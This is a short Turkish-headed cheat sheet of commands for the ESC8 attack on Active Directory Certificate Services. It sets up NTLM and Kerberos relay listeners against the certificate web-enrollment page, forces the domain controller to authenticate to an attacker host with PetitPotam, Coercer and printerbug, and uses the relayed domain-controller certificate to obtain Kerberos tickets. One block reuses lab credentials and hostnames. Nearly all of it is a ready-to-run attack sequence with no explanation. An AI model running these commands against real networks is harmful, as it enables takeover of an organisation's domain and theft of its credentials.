# ESC8 — NTLM Relay ile AD CS Web Enrollment İstismarı
```bash
// Added rogue DNS Record
bloodyAD -u Rosie.Powell -p Cicada123 -d cicada.vl -k --host DC-JPQ225.cicada.vl add dnsRecord DC-JPQ2251UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAYBAAAA <KALI IP>

// Set Listener
impacket-ntlmrelayx \
  -t http://dc-jpq225.cicada.vl/certsrv/certfnsh.asp \
  --adcs \
  --template DomainController \
  -smb2support

// Coercion
nxc smb DC-JPQ225.cicada.vl -u Rosie.Powell -p Cicada123 -k -M coerce_plus -o LISTENER=DC-JPQ2251UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAYBAAAA METHOD=PetitPotam

// Kerberos Auth
certipy auth -pfx dc-jpq225.pfx -dc-ip 10.129.234.48
```

# Keşif (Reconnaissance)
```bash
certipy find -u 'user@domain.local' -p 'Password123' -dc-ip 10.10.10.10 -vulnerable

crackmapexec ldap 10.10.10.10 -u user -p Password123 -M adcs

curl -k http://10.10.10.10/certsrv/
```

# NTLM Relay Kurulumu
```bash
impacket-ntlmrelayx -t http://10.10.10.10/certsrv/certfnsh.asp -smb2support --adcs --template 'DomainController'
impacket-ntlmrelayx -t http://CA.domain.local/certsrv/certfnsh.asp -smb2support --adcs --template 'Machine'
```

# NTLM Kimlik Doğrulaması Tetikleme
```bash
python3 PetitPotam.py -d domain.local -u user -p Password123 <attacker-ip> <DC-ip>

python3 Coercer.py coerce -u user -p Password123 -d domain.local -l <attacker-ip> -t <DC-ip>

python3 printerbug.py domain.local/user:Password123@<DC-ip> <attacker-ip>
```

# Kerberos Kimlik Doğrulaması Tetikleme
```bash
pip install krbrelayx

python3 krbrelayx.py --target http://CA.domain.local/certsrv/certfnsh.asp --adcs --template DomainController

python3 printerbug.py -no-ntlm domain.local/user:Password123@<DC-ip> <attacker-ip>
```

# Sertifika ile Kimlik Doğrulama
```bash
certipy auth -pfx dc.pfx -dc-ip 10.10.10.10

python3 gettgtpkinit.py -cert-pfx dc.pfx domain.local/DC$ dc.ccache

// WebDAV + Kerberos Coercion
crackmapexec smb 10.10.10.10 -u user -p Password123 -M webdav

python3 Coercer.py coerce -u user -p Password123 -d domain.local -l <attacker-ip> -t <DC-ip> --webdav
```
